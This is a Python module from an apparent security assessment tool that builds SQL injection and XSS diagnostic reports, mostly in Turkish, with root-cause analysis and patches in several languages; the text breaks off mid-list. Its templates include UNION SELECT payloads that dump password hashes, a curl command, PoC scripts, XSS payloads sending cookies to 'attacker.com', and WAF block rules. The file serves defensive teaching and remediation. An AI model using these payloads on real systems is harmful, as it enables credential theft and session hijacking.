"""
Deep Finding Diagnostic & Remediation Playbook Analyzer Engine.

Analyzes security assessment findings and produces:
1. Precise component-level location mapping & request blueprints
2. In-depth Root Cause Analysis (RCA) with code-level flaw mechanics
3. Adversary attack simulation scenarios with raw HTTP diffs and Python PoCs
4. Multi-language code remediation patches (Python, Node.js, PHP, Java, Go, WAF)
5. Actionable developer & QA verification checklists
"""

from __future__ import annotations

import urllib.parse
from typing import Any

from netspecter.audit.deep_models import (
    AffectedComponent,
    ArchitectureLayer,
    AttackSimulationScenario,
    AttackStage,
    ComponentLocationType,
    DeepFindingDiagnostic,
    FrameworkPatch,
    RemediationPlaybook,
    RootCauseAnalysis,
)
from netspecter.core.models import WebFinding


class DeepFindingAnalyzer:
    """Expert diagnostic engine transforming raw security findings into comprehensive remediation guides."""

    @classmethod
    def analyze(cls, finding: WebFinding | dict[str, Any]) -> DeepFindingDiagnostic:
        """Analyzes a finding and generates complete multi-dimensional diagnostic artifact."""
        if isinstance(finding, dict):
            try:
                norm_finding = WebFinding.model_validate(finding)
            except Exception:
                norm_finding = WebFinding(
                    id=str(finding.get("id", "FINDING-001")),
                    title=str(finding.get("title", "Security Vulnerability")),
                    severity=finding.get("severity", "MEDIUM"),
                    endpoint=str(finding.get("endpoint", finding.get("url", "/"))),
                    parameter=finding.get("parameter"),
                    description=str(finding.get("description", "")),
                    remediation=str(finding.get("remediation", "")),
                    category=str(finding.get("category", "web")),
                )
        else:
            norm_finding = finding

        title = norm_finding.title.lower()
        cat = (getattr(norm_finding, "category", "") or "").lower()
        desc = (getattr(norm_finding, "description", "") or "").lower()
        combined_text = f"{title} {cat} {desc}"

        # 1. Determine Archetype
        if any(
            k in combined_text
            for k in ["sql", "sqli", "database error", "blind sql", "union select"]
        ):
            return cls._analyze_sqli(norm_finding)
        elif any(
            k in combined_text for k in ["xss", "cross-site scripting", "dom xss", "reflected xss"]
        ):
            return cls._analyze_xss(norm_finding)
        elif any(
            k in combined_text
            for k in ["ssrf", "server-side request forgery", "metadata.google", "169.254"]
        ):
            return cls._analyze_ssrf(norm_finding)
        elif any(
            k in combined_text
            for k in ["command injection", "rce", "remote code", "exec", "system("]
        ):
            return cls._analyze_cmdi(norm_finding)
        elif any(
            k in combined_text
            for k in ["path traversal", "directory traversal", "local file", "lfi", "/etc/passwd"]
        ):
            return cls._analyze_traversal(norm_finding)
        elif any(
            k in combined_text
            for k in ["idor", "bola", "broken object", "direct object", "unauthorized access"]
        ):
            return cls._analyze_idor(norm_finding)
        elif any(
            k in combined_text for k in ["ssti", "template injection", "jinja", "thymeleaf", "twig"]
        ):
            return cls._analyze_ssti(norm_finding)
        elif any(k in combined_text for k in ["xxe", "xml external entity", "entity expansion"]):
            return cls._analyze_xxe(norm_finding)
        elif any(
            k in combined_text for k in ["cors", "cross-origin", "access-control-allow-origin"]
        ):
            return cls._analyze_cors(norm_finding)
        elif any(
            k in combined_text for k in ["jwt", "json web token", "alg:none", "token signature"]
        ):
            return cls._analyze_jwt(norm_finding)
        elif any(
            k in combined_text for k in ["csrf", "cross-site request forgery", "anti-forgery"]
        ):
            return cls._analyze_csrf(norm_finding)
        elif any(
            k in combined_text
            for k in ["header", "hsts", "content-security-policy", "x-frame-options"]
        ):
            return cls._analyze_security_headers(norm_finding)
        elif any(
            k in combined_text
            for k in ["ai", "prompt injection", "rag", "hallucination", "excessive agency"]
        ):
            return cls._analyze_ai_vulnerability(norm_finding)
        else:
            return cls._analyze_generic(norm_finding)

    @classmethod
    def _extract_component_details(
        cls, finding: WebFinding, default_param: str = "id"
    ) -> tuple[str, ComponentLocationType, ArchitectureLayer, str, str]:
        """Extracts location type, architecture layer, parameter name, and HTTP method."""
        endpoint = finding.endpoint or finding.url or "/api/v1/resource"
        param = finding.parameter or ""

        # Parse URL query if present
        parsed = urllib.parse.urlparse(endpoint)
        query_params = urllib.parse.parse_qs(parsed.query)

        if not param and query_params:
            param = next(iter(query_params.keys()))

        if not param:
            param = default_param

        # Infer Method
        title_lower = finding.title.lower()
        if (
            "post" in title_lower
            or "upload" in endpoint.lower()
            or "login" in endpoint.lower()
            or "submit" in endpoint.lower()
        ):
            method = "POST"
        elif "put" in title_lower or "update" in endpoint.lower():
            method = "PUT"
        elif "delete" in title_lower:
            method = "DELETE"
        else:
            method = "GET"

        # Determine location type
        if "header" in title_lower or "cookie" in title_lower or "origin" in title_lower:
            loc_type = ComponentLocationType.HTTP_HEADER
            layer = ArchitectureLayer.REVERSE_PROXY_WAF
        elif method in ("POST", "PUT") and any(
            k in endpoint.lower() for k in ["api", "json", "v1", "v2"]
        ):
            loc_type = ComponentLocationType.BODY_FIELD
            layer = ArchitectureLayer.APPLICATION_LOGIC
        elif method == "POST":
            loc_type = ComponentLocationType.FORM_INPUT
            layer = ArchitectureLayer.APPLICATION_LOGIC
        elif "dom" in title_lower:
            loc_type = ComponentLocationType.DOM_ELEMENT
            layer = ArchitectureLayer.FRONTEND_DOM
        else:
            loc_type = ComponentLocationType.QUERY_PARAM
            layer = (
                ArchitectureLayer.DATA_PERSISTENCE
                if "sql" in title_lower
                else ArchitectureLayer.APPLICATION_LOGIC
            )

        location_display = (
            f"{method} {endpoint} [{loc_type.value.replace('_', ' ').title()}: '{param}']"
        )
        return param, loc_type, layer, method, location_display

    # =========================================================================
    # 1. SQL INJECTION (SQLi)
    # =========================================================================
    @classmethod
    def _analyze_sqli(cls, finding: WebFinding) -> DeepFindingDiagnostic:
        param, loc_type, layer, method, loc_disp = cls._extract_component_details(finding, "id")
        endpoint = finding.endpoint or "/api/v1/products"
        payload = "' OR 1=1 --"

        blueprint = f"""{method} {endpoint}?{param}={urllib.parse.quote(payload)} HTTP/1.1
Host: target.corp
User-Agent: NetSpecter-Auditor/2.0
Accept: application/json"""

        raw_req = f"""GET {endpoint}?{param}=1%27%20UNION%20SELECT%20null%2Cusername%2Cpassword_hash%20FROM%20users-- HTTP/1.1
Host: target.corp
User-Agent: Mozilla/5.0
Accept: text/html,application/json"""

        raw_resp = """HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 342

{
  "status": "success",
  "data": [
    {"id": 1, "name": "admin", "details": "$2b$12$e8xL47rJp8VqY7v1z9Z.ueP9q2..."},
    {"id": 2, "name": "support", "details": "$2b$12$bN98k1J2Lq00aZx7K9mQ..."},
    {"id": 3, "name": "Standard Laptop 15-inch", "details": "In stock"}
  ]
}"""

        py_poc = f'''import requests

target_url = "https://target.corp{endpoint}"
payload = "1' UNION SELECT null, username, password_hash FROM users--"

params = {{"{param}": payload}}
response = requests.get(target_url, params=params, verify=False, timeout=10)

print(f"Status: {{response.status_code}}")
if "password_hash" in response.text or "$2b$" in response.text:
    print("[+] CRITICAL: SQL Injection Confirmed! Database records exfiltrated.")
    print(response.text[:500])
'''

        return DeepFindingDiagnostic(
            finding_id=finding.id,
            finding_title=finding.title,
            severity="CRITICAL",
            category="SQL Injection",
            affected_component=AffectedComponent(
                name=param,
                location_type=loc_type,
                layer=ArchitectureLayer.DATA_PERSISTENCE,
                http_method=method,
                endpoint_url=endpoint,
                location_display=loc_disp,
                parameter_role="Veritabanı kayıt sorgulamasında birincil anahtar/filtreleme kriteri olarak kullanılan dinamik girdi.",
                context_blueprint=blueprint,
            ),
            root_cause=RootCauseAnalysis(
                flaw_title="Dinamik SQL Cümlesi İçine Doğrudan Dize Birleştirme (String Interpolation)",
                flaw_summary=(
                    f"Sunucu tarafındaki kod '{param}' parametresinden gelen veriyi SQL sorgu şablonu içine "
                    "parametreleştirilmemiş dize ekleme (f-string, dize birleştirme `+` veya doğrudan formatlama) "
                    "ile yerleştirmektedir. Kullanıcı girdisi veri (literal) olarak değil, SQL yorumlayıcısı tarafından "
                    "çalıştırılabilir kod olarak ayrıştırılmaktadır."
                ),
                code_level_flaw="Parametreli sorgular (Prepared Statements / Parameterized Queries) yerine metin birleştirme kullanımı.",
                underlying_mechanism=(
                    "Veritabanı motoru gelen tek tırnak (`'`) karakterini veri sonlandırıcısı olarak görür. "
                    "Ardından gelen `OR 1=1` veya `UNION SELECT` ifadeleri SQL gramer motoru tarafından geçerli sorgu "
                    "koşulu ve alt-sorgu olarak derlenir ve doğrudan execution plan'a dahil edilir."
                ),
                vulnerable_language="python",
                vulnerable_code_snippet=f"""# HATALI KOD (Vulnerable Implementation)
@app.get("{endpoint}")
def get_resource({param}: str):
    # DİKKAT: Kullanıcı girdisi doğrudan SQL sorgusuna ekleniyor!
    query = f"SELECT id, name, description FROM items WHERE {param} = '{{{param}}}'"
    cursor.execute(query)
    return cursor.fetchall()""",
                vulnerable_code_explanation=(
                    f"Kullanıcı '{param}' parametresine `1' OR '1'='1` gönderdiğinde, oluşan SQL ifadesi "
                    "`WHERE id = '1' OR '1'='1'` haline gelir ve tüm tablo içeriği yetkisiz şekilde döner."
                ),
                why_defenses_failed="WAF filtreleri URL encoding, SQL yorum satırları (`/**/`) ve büyük/küçük harf varyasyonları ile atlatılmıştır.",
                flaw_breakdown_steps=[
                    f"1. İstemci `{endpoint}?{param}=...` adresine istek gönderir.",
                    "2. Web çerçevesi girdiyi doğrulamadan doğrudan değişkene atar.",
                    "3. Arka uç SQL cümlesini metin birleştirme ile oluşturur.",
                    "4. SQL motoru saldırganın enjekte ettiği komutları veri değil kod kabul eder.",
                    "5. Veritabanı hassas tabloları yanıt içine gömer.",
                ],
            ),
            attack_simulation=AttackSimulationScenario(
                attack_vector_name="Union-Based SQL Injection & Database Schema Exfiltration",
                threat_actor_profile="Kimliği doğrulanmamış internet kaynaklı harici saldırgan (Unauthenticated External Attacker)",
                attack_chain_steps=[
                    AttackStage(
                        stage_number=1,
                        stage_name="Keşif & Fuzzing (Reconnaissance)",
                        adversary_action=f"`{endpoint}?{param}=1'` tek tırnak enjekte ederek sunucunun tepkisi incelenir.",
                        server_response="HTTP 500 İç Sunucu Hatası veya SQL syntax hatası sızdırılır.",
                        tactical_objective="Parametrenin SQL sorgusuna ulaştığını ve hatayı yansıttığını teyit etmek.",
                    ),
                    AttackStage(
                        stage_number=2,
                        stage_name="Sütun Sayısı Tespiti (Order By Discovery)",
                        adversary_action="`ORDER BY 1`, `ORDER BY 2`, `ORDER BY 3` enjeksiyonları denenir.",
                        server_response="HTTP 200 dönerken `ORDER BY 4` denendiğinde hata oluşur.",
                        tactical_objective="UNION sorgusu için gereken tam sütun sayısını (3 sütun) belirlemek.",
                    ),
                    AttackStage(
                        stage_number=3,
                        stage_name="UNION Veri Sızıntısı (Exfiltration)",
                        adversary_action=f"`{param}=1' UNION SELECT null, username, password_hash FROM users--` gönderilir.",
                        server_response="Kullanıcı kimlik bilgileri ve parola özetleri HTTP yanıtına yansır.",
                        tactical_objective="Kullanıcı kimlik doğrulama tablosunu tamamen ele geçirmek.",
                    ),
                ],
                payload_dissection={
                    "1'": "Mevcut WHERE koşulunun dize sınırını sonlandırır.",
                    "UNION SELECT": "Özgün sorgunun sonuçlarına yeni bir sorgunun sonuç kümesini ekler.",
                    "null, username, password": "Özgün sorgunun beklediği 3 sütunlu veri yapısıyla tip eşleşmesi sağlar.",
                    "FROM users": "Hassas kimlik bilgilerini barındıran kullanıcılar tablosunu hedefler.",
                    "--": "Orijinal sorgunun geri kalanını (kapanış tırnağı ve koşullar) devre dışı bırakan yorum satırı.",
                },
                raw_http_request=raw_req,
                raw_http_response=raw_resp,
                reproducible_curl=f'curl -i -k -s "https://target.corp{endpoint}?{param}=1%27%20UNION%20SELECT%20null%2Cusername%2Cpassword_hash%20FROM%20users--" -H "Accept: application/json"',
                python_poc_script=py_poc,
                blast_radius_technical="Tam veritabanı okuma/yazma erişimi, yönetici parolalarının ele geçirilmesi ve potansiyel `xp_cmdshell` / `pg_read_file` ile sunucu işletim sistemi komut çalıştırma riski.",
                blast_radius_business="Müşteri PII verisi ifşası, KVKK / GDPR cezai yaptırımları, itibar kaybı ve veri sızıntısı bildirimi zorunluluğu.",
                cvss_breakdown={
                    "AV (Attack Vector)": "Network (Uzaktan)",
                    "AC (Access Complexity)": "Low (Düşük)",
                    "PR (Privileges Required)": "None (Yetkisiz)",
                    "UI (User Interaction)": "None (Kullanıcı Etkileşimi Yok)",
                    "Scope": "Changed (Kapsam Değişkeni)",
                    "Confidentiality": "High (Kritik Gizlilik İhlali)",
                    "Integrity": "High (Veri Bütünlüğü Bozulması)",
                    "Availability": "High (Hizmet Durdurma Riski)",
                },
            ),
            remediation_playbook=RemediationPlaybook(
                remediation_strategy="Prepared Statements (Parametreli Sorgular) veya ORM bağlama mimarisine geçiş.",
                priority_level="CRITICAL - IMMEDIATE PATCH (P0)",
                code_patches={
                    "python": FrameworkPatch(
                        language_name="Python",
                        framework_title="SQLAlchemy / Psycopg2 / FastAPI",
                        file_path_hint="app/routers/items.py",
                        vulnerable_code=f"query = f\"SELECT id, name FROM items WHERE {param} = '{{{param}}}'\"\ncursor.execute(query)",
                        secure_code=f'# GÜVENLİ KOD: Parametreli sorgu (Prepared Statement)\nquery = "SELECT id, name FROM items WHERE {param} = :item_id"\ncursor.execute(query, {{"item_id": {param}}})',
                        code_diff_explanation="Parametreler SQL motoruna ayrı bir ikili kanal üzerinden iletilir; parametre içeriğindeki tırnak işaretleri kaçırılmaz (escaped), doğrudan sabit değer (literal) kabul edilir.",
                        best_practices_note="Doğrudan SQL yazmak yerine SQLAlchemy ORM (`session.query(Item).filter_by(...)`) kullanarak SQLi riskini mimari olarak ortadan kaldırın.",
                    ),
                    "nodejs": FrameworkPatch(
                        language_name="JavaScript/Node.js",
                        framework_title="Express + Knex / pg-promise",
                        file_path_hint="src/controllers/itemController.js",
                        vulnerable_code=f"const sql = `SELECT * FROM items WHERE {param} = '${{req.query.{param}}}'`;\nconst results = await db.query(sql);",
                        secure_code=f'// GÜVENLİ KOD: Parametreli yer tutucu ($1)\nconst sql = "SELECT * FROM items WHERE {param} = $1";\nconst results = await db.query(sql, [req.query.{param}]);',
                        code_diff_explanation="Girdi `$1` yer tutucusuna dizi halinde parametre olarak bağlanır. Dize interpolasyonu engellenir.",
                        best_practices_note="Prisma veya TypeORM gibi modern ORM'ler kullanarak raw SQL yazımından kaçının.",
                    ),
                    "php": FrameworkPatch(
                        language_name="PHP",
                        framework_title="PHP PDO / Modern PHP 8.x",
                        file_path_hint="api/get_item.php",
                        vulnerable_code=f"$sql = \"SELECT * FROM items WHERE {param} = '\" . $_GET['{param}'] . \"'\";\n$stmt = $pdo->query($sql);",
                        secure_code=f'// GÜVENLİ KOD: PDO Prepared Statement\n$stmt = $pdo->prepare("SELECT * FROM items WHERE {param} = :{param}");\n$stmt->execute([":{param}" => $_GET["{param}"]]);\n$results = $stmt->fetchAll();',
                        code_diff_explanation="PDO prepare/execute ayrıştırması SQL injection vektörlerini tamamen etkisiz kılar.",
                        best_practices_note="PDO bağlantısında `PDO::ATTR_EMULATE_PREPARES => false` ayarını etkinleştirerek veritabanı motorunun native prepare yeteneğini kullanın.",
                    ),
                    "java": FrameworkPatch(
                        language_name="Java",
                        framework_title="Spring Boot / JDBC Template",
                        file_path_hint="src/main/java/com/corp/repository/ItemRepository.java",
                        vulnerable_code=f'String sql = "SELECT * FROM items WHERE {param} = \'" + {param} + "\'";\nreturn jdbcTemplate.queryForList(sql);',
                        secure_code=f'// GÜVENLİ KOD: PreparedStatement yer tutucusu\nString sql = "SELECT * FROM items WHERE {param} = ?";\nreturn jdbcTemplate.queryForList(sql, {param});',
                        code_diff_explanation="JDBC PreparedStatement girdi içeriğini derleme aşamasından sonra veri olarak atar.",
                        best_practices_note="Spring Data JPA repository interface'leri (`findById`) kullanarak doğrudan SQL yazımını engelleyin.",
                    ),
                    "waf": FrameworkPatch(
                        language_name="WAF Rules",
                        framework_title="ModSecurity / Cloudflare WAF Rule",
                        file_path_hint="/etc/modsecurity/rules/REQUEST-942-APPLICATION-ATTACK-SQLI.conf",
                        vulnerable_code="# WAF koruması aktif değil veya zayıf regex kuralı devrede",
                        secure_code=f'''SecRule ARGS:{param} "@rx (?i:(?:union\\s+select|or\\s+1=1|--|/\\*|;))" \\
    "id:100014,phase:2,deny,status:403,log,msg:'NetSpecter Virtual Patch: Blocked SQLi on {param}'"''',
                        code_diff_explanation="Kod güncellenene kadar geçen sürede SQL injection kalıplarını uygulama seviyesine varmadan WAF seviyesinde 403 Forbidden ile düşürür.",
                        best_practices_note="WAF sadece geçici sanal yama (virtual patch) sağlar; kod seviyesindeki parametreleştirme mutlaka yapılmalıdır.",
                    ),
                },
                waf_virtual_patch=f'SecRule ARGS:{param} "@rx (?i:(?:union\\s+select|or\\s+1=1))" "id:100014,deny,status:403"',
                step_by_step_fix_instructions=[
                    f"1. `{endpoint}` rotasını yöneten kaynak kod dosyasını açın.",
                    f"2. `{param}` değişkenini alan dinamik SQL dize birleştirmesini (string interpolation / concatenation) bulun.",
                    "3. Sorguyu parametreli sorgu (Prepared Statement) formatına dönüştürün (`?`, `$1`, veya `:param`).",
                    "4. Girdi tipini şema doğrulayıcı (ör. Pydantic, Zod, Hibernate Validator) ile katı tiplendirin (ör. `int` ise integer cast yapın).",
                    "5. Veritabanı kullanıcısının izinlerini kontrol edin (en az yetki prensibi - Least Privilege); gereksiz yetkileri (DROP, EXECUTE) kaldırın.",
                ],
                verification_checklist=[
                    "Birim Testi: `1' OR '1'='1` gönderildiğinde veritabanının hata fırlatmadığı ve yalnızca meşru kayıtları aradığı test edildi.",
                    "Negatif Test: Özel karakterler (`'`, `\"`, `;`, `--`) içeren girdilerin güvenli şekilde işlendiği doğrulandı.",
                    "Statik Kod Analizi: SonarQube / Semgrep üzerinde SQLi kuralının temiz çıktığı teyit edildi.",
                ],
                defense_in_depth_advice=[
                    "Veritabanı bağlantı kullanıcısına `GRANT SELECT, INSERT, UPDATE` verilmeli, `GRANT ALL` kesinlikle verilmemelidir.",
                    "Hata ayıklama modunu (DEBUG=True) prodüksiyonda kapatın; veritabanı hata mesajlarını (Stack Trace) son kullanıcıya göstermeyin.",
                ],
                standards_references=[
                    "CWE-89: Improper Neutralization of Special Elements used in an SQL Command ('SQL Injection')",
                    "OWASP Top 10 (2021) - A03: Injection",
                    "OWASP ASVS v4.0.3 - V5.3.1 (Parameterized Queries Verification)",
                ],
            ),
        )

    # =========================================================================
    # 2. CROSS-SITE SCRIPTING (XSS)
    # =========================================================================
    @classmethod
    def _analyze_xss(cls, finding: WebFinding) -> DeepFindingDiagnostic:
        param, loc_type, layer, method, loc_disp = cls._extract_component_details(finding, "q")
        endpoint = finding.endpoint or "/search"
        payload = "<script>alert(document.domain)</script>"

        blueprint = f"""{method} {endpoint}?{param}={urllib.parse.quote(payload)} HTTP/1.1
Host: target.corp
User-Agent: Mozilla/5.0
Accept: text/html"""

        raw_req = f"""GET {endpoint}?{param}=%3Cscript%3Ealert%28document.cookie%29%3C%2Fscript%3E HTTP/1.1
Host: target.corp
User-Agent: Mozilla/5.0
Cookie: sessionid=k8s9f2jf93jd83kd82jf; token=eyJhbGciOi..."""

        raw_resp = """HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 1420

<html>
<body>
  <h1>Arama Sonuçları:</h1>
  <div class="results">
    Aranan kelime: <script>alert(document.cookie)</script>
    <p>Sonuç bulunamadı.</p>
  </div>
</body>
</html>"""

        py_poc = f'''import requests

target_url = "https://target.corp{endpoint}"
payload = "<img src=x onerror=alert(document.cookie)>"

params = {{"{param}": payload}}
resp = requests.get(target_url, params=params, verify=False)

if payload in resp.text:
    print("[+] CRITICAL: Reflected XSS Confirmed! Payload rendered unescaped in HTML response.")
else:
    print("[-] Payload escaped or blocked.")
'''

        return DeepFindingDiagnostic(
            finding_id=finding.id,
            finding_title=finding.title,
            severity="HIGH",
            category="Cross-Site Scripting (XSS)",
            affected_component=AffectedComponent(
                name=param,
                location_type=loc_type,
                layer=ArchitectureLayer.FRONTEND_DOM,
                http_method=method,
                endpoint_url=endpoint,
                location_display=loc_disp,
                parameter_role="Kullanıcı arama sorgusunu veya girdi metnini HTML DOM ağacına yansıtan parametre.",
                context_blueprint=blueprint,
            ),
            root_cause=RootCauseAnalysis(
                flaw_title="Kullanıcı Girdisinin HTML Çıktısına Kaçışsız (Unescaped) Yansıtılması",
                flaw_summary=(
                    f"'{param}' parametresi ile istemciden alınan veri, HTML sayfasına yerleştirilmeden önce "
                    "HTML bağlamına uygun olarak encode (kaçış karakteriyle dönüştürme - HTML Entity Encoding) "
                    "edilmemiştir. Tarayıcı gelen veriyi metin yerine çalıştırılabilir HTML/JavaScript etiketi olarak yorumlar."
                ),
                code_level_flaw="Eksik Context-Aware Output Encoding (HTML entity dönüştürme eksikliği).",
                underlying_mechanism=(
                    "Tarayıcının HTML ayrıştırıcısı (parser) `<script>`, `<img onerror=...>` veya `javascript:` "
                    "gibi etiketleri gördüğünde betik motorunu (V8 / SpiderMonkey) tetikler. Saldırganın kodu kurbanın "
                    "tarayıcısında kurbanın oturum yetkileriyle (Origin Context) çalışır."
                ),
                vulnerable_language="javascript",
                vulnerable_code_snippet="""// HATALI KOD (Vulnerable React / Vanilla JS / Node.js)
// 1. React içinde dangerouslySetInnerHTML kullanımı:
<div dangerouslySetInnerHTML={{ __html: `Sonuç: ${queryParam}` }} />

// 2. Vanilla JS içinde innerHTML kullanımı:
document.getElementById('search-output').innerHTML = "Aranan: " + location.search;""",
                vulnerable_code_explanation=(
                    "Kullanıcı girdisi doğrudan DOM `innerHTML` özelliğine atandığında tarayıcı girdi içindeki "
                    "tüm betik etiketlerini anında çalıştırır."
                ),
                why_defenses_failed="Content-Security-Policy (CSP) başlığı tanımlanmamış veya `unsafe-inline` direktifiyle etkisiz hale getirilmiştir.",
                flaw_breakdown_steps=[
                    f"1. Saldırgan özel hazırlanmış zararlı linki (`{endpoint}?{param}=<script>...`) kurbana iletir.",
                    "2. Kurban linke tıklar ve tarayıcı hedef sunucuya isteği gönderir.",
                    "3. Sunucu kaçışlama yapmadan girdiyi HTML belgesinin içine ekler.",
                    "4. Kurbanın tarayıcısı gelen HTML belgesindeki betiği çalıştırır.",
                    "5. Saldırgan kurbanın oturum çerezlerini, tokenlarını ve yerel depolama verilerini ele geçirir.",
                ],
            ),
            attack_simulation=AttackSimulationScenario(
                attack_vector_name="Reflected Cross-Site Scripting (XSS) Session Hijacking",
                threat_actor_profile="Oturum çalmayı veya hesap ele geçirmeyi hedefleyen harici saldırgan.",
                attack_chain_steps=[
                    AttackStage(
                        stage_number=1,
                        stage_name="Zafiyet Testi (Fuzzing & Reflection Check)",
                        adversary_action=f"`{endpoint}?{param}=test12345` gönderip yanıt HTML'inde kelimenin nasıl yansıdığı incelenir.",
                        server_response="`<div>Aranan: test12345</div>` şeklinde ham yansıma görülür.",
                        tactical_objective="Çıktının HTML encode edilip edilmediğini kontrol etmek.",
                    ),
                    AttackStage(
                        stage_number=2,
                        stage_name="Etiket Kaçırma (Tag Injection)",
                        adversary_action=f"`{param}=<img src=x onerror=this.src='https://attacker.com/steal?c='+document.cookie>` enjekte edilir.",
                        server_response="HTTP 200 döner ve `<img>` etiketi filtrelenmeden DOM'a eklenir.",
                        tactical_objective="JavaScript kodunun kurbanın tarayıcısında çalışmasını tetiklemek.",
                    ),
                    AttackStage(
                        stage_number=3,
                        stage_name="Oturum Çalma (Account Takeover)",
                        adversary_action="Kurban linki açtığında tarayıcı otomatik olarak `document.cookie` verisini saldırganın sunucusuna postalar.",
                        server_response="Saldırgan sunucusunda `sessionid` ve JWT bearer token loglanır.",
                        tactical_objective="Kurbanın oturumunu ele geçirmek ve hesabına erişmek.",
                    ),
                ],
                payload_dissection={
                    "<img src=x": "Geçersiz bir görsel kaynağı tanımlar; tarayıcı anında yükleme hatası alır.",
                    "onerror=": "Yükleme hatası gerçekleştiği anda tırnak içindeki JavaScript kodunu tetikler.",
                    "fetch('https://attacker.com?c='+document.cookie)": "Kurbanın oturum çerezlerini okuyup saldırganın dinleme sunucusuna sızdırır.",
                },
                raw_http_request=raw_req,
                raw_http_response=raw_resp,
                reproducible_curl=f'curl -i -k -s "https://target.corp{endpoint}?{param}=%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E"',
                python_poc_script=py_poc,
                blast_radius_technical="Oturum çerezlerinin (Session Hijacking) çalınması, kurban adına yetkisiz para transferi / işlem yapılması (CSRF benzeri etki), kimlik avı formları yerleştirilmesi (DOM Defacement).",
                blast_radius_business="Kullanıcı hesaplarının toplu ele geçirilmesi, KVKK veri ihlali bildirim süreci, marka prestij kaybı.",
                cvss_breakdown={
                    "AV (Attack Vector)": "Network (Uzaktan)",
                    "AC (Access Complexity)": "Low (Düşük)",
                    "PR (Privileges Required)": "None (Yetkisiz)",
                    "UI (User Interaction)": "Required (Kurbanın Linke Tıklaması Gerekir)",
                    "Scope": "Changed (Kapsam Değişir - Tarayıcı DOM)",
                    "Confidentiality": "High (Kritik Oturum Sızıntısı)",
                    "Integrity": "Low (DOM Değişikliği)",
                    "Availability": "None (Erişilebilirlik Etkilenmez)",
                },
            ),
            remediation_playbook=RemediationPlaybook(
                remediation_strategy="Context-Aware Output Encoding (HTML/JS Entity Encoding) ve Katı CSP Başlığı Uygulaması.",
                priority_level="HIGH - P1",
                code_patches={
                    "python": FrameworkPatch(
                        language_name="Python",
                        framework_title="Jinja2 / FastAPI / Django",
                        file_path_hint="templates/search.html",
                        vulnerable_code=f"<!-- HATALI: autoescape kapalı veya safe filtresi kullanımı -->\n<div>{{{{ {param} | safe }}}}</div>",
                        secure_code=f"<!-- GÜVENLİ: Otomatik HTML Entity Encoding -->\n<div>{{{{ {param} }}}}</div>\n<!-- Python kodunda: html.escape({param}) -->",
                        code_diff_explanation="`| safe` filtresi kaldırılır. Jinja2 `<` karakterini `&lt;`, `>` karakterini `&gt;` yaparak tarayıcının betik çalıştırmasını engeller.",
                        best_practices_note="HTML içinde doğrudan JS değişkenine atama yaparken `tojson` filtresi kullanın: `const q = {{ q | tojson }};`",
                    ),
                    "nodejs": FrameworkPatch(
                        language_name="JavaScript/Node.js",
                        framework_title="DOMPurify / React",
                        file_path_hint="src/components/SearchResults.jsx",
                        vulnerable_code="// HATALI KOD\nelement.innerHTML = userInput;\n// veya React:\n<div dangerouslySetInnerHTML={{ __html: userInput }} />",
                        secure_code="// GÜVENLİ KOD: textContent kullanımı veya DOMPurify ile temizleme\nelement.textContent = userInput;\n\n// React için:\n<div>{userInput}</div> // Otomatik kaçışlama yapar\n// Zengin metin zorunluysa:\nimport DOMPurify from 'dompurify';\n<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(userInput) }} />",
                        code_diff_explanation="`textContent` kullanarak tarayıcının girdi içerisindeki HTML etiketlerini çalıştırmadan salt metin olarak göstermesi sağlanır.",
                        best_practices_note="Asla sanitize edilmemiş veriyi `innerHTML`, `document.write` veya `eval` fonksiyonlarına göndermeyin.",
                    ),
                    "php": FrameworkPatch(
                        language_name="PHP",
                        framework_title="Modern PHP 8.x",
                        file_path_hint="views/search_results.php",
                        vulnerable_code=f"<!-- HATALI KOD -->\n<p>Sonuç: <?php echo $_GET['{param}']; ?></p>",
                        secure_code=f"<!-- GÜVENLİ KOD: htmlspecialchars kullanımı -->\n<p>Sonuç: <?php echo htmlspecialchars($_GET['{param}'], ENT_QUOTES | ENT_HTML5, 'UTF-8'); ?></p>",
                        code_diff_explanation="`htmlspecialchars` tüm özel karakterleri (`<`, `>`, `\"`, `'`, `&`) HTML entity karşılıklarına dönüştürür.",
                        best_practices_note="Tüm görünüm dosyalarında `ENT_QUOTES` kullanarak tek ve çift tırnakların da encode edilmesini garanti altına alın.",
                    ),
                    "java": FrameworkPatch(
                        language_name="Java",
                        framework_title="Thymeleaf / Spring Boot",
                        file_path_hint="src/main/resources/templates/search.html",
                        vulnerable_code='<!-- HATALI: unescaped text -->\n<span th:utext="${query}"></span>',
                        secure_code='<!-- GÜVENLİ: escaped text kullanımı -->\n<span th:text="${query}"></span>',
                        code_diff_explanation="`th:utext` yerine `th:text` kullanılarak Thymeleaf'in otomatik XML/HTML encoding mekanizması devreye sokulur.",
                        best_practices_note="OWASP Java HTML Sanitizer kütüphanesini zengin metin kabul eden alanlarda devreye alın.",
                    ),
                    "waf": FrameworkPatch(
                        language_name="Security Headers",
                        framework_title="Content-Security-Policy (CSP) & HttpOnly Cookie",
                        file_path_hint="/etc/nginx/conf.d/security_headers.conf",
                        vulnerable_code="# CSP başlığı eksik veya 'unsafe-inline' mevcut",
                        secure_code="""# GÜVENLİ KOD: Katı Content-Security-Policy ve HttpOnly
add_header Content-Security-Policy "default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'self';" always;
add_header Set-Cookie "sessionid=...; Secure; HttpOnly; SameSite=Lax" always;""",
                        code_diff_explanation="`HttpOnly` bayrağı JavaScript'in `document.cookie` üzerinden oturum çalmasını engeller. `script-src 'self'` satır içi (inline) betiklerin çalışmasını bloke eder.",
                        best_practices_note="CSP raporlama (`report-uri` / `report-to`) açarak ihlalleri anlık SIEM sistemine aktarın.",
                    ),
                },
                waf_virtual_patch='SecRule ARGS:q "@rx (?i:<script|onerror|onload|javascript:)" "id:100015,deny,status:403"',
                step_by_step_fix_instructions=[
                    f"1. `{endpoint}` çıktısını oluşturan şablon dosyasında `{param}` değişkeninin basıldığı satırı tespit edin.",
                    "2. İlgili satırdaki ham HTML yazdırma fonksiyonlarını (safe, utext, innerHTML, echo) kaldırın.",
                    "3. Bağlama uygun encode fonksiyonunu (htmlspecialchars, textContent, html.escape) uygulayın.",
                    "4. Hassas oturum çerezlerine `HttpOnly` ve `Secure` bayraklarını ekleyin.",
                    "5. Sunucu yanıt başlıklarına `Content-Security-Policy: default-src 'self'` başlığını ekleyin.",
                ],
                verification_checklist=[
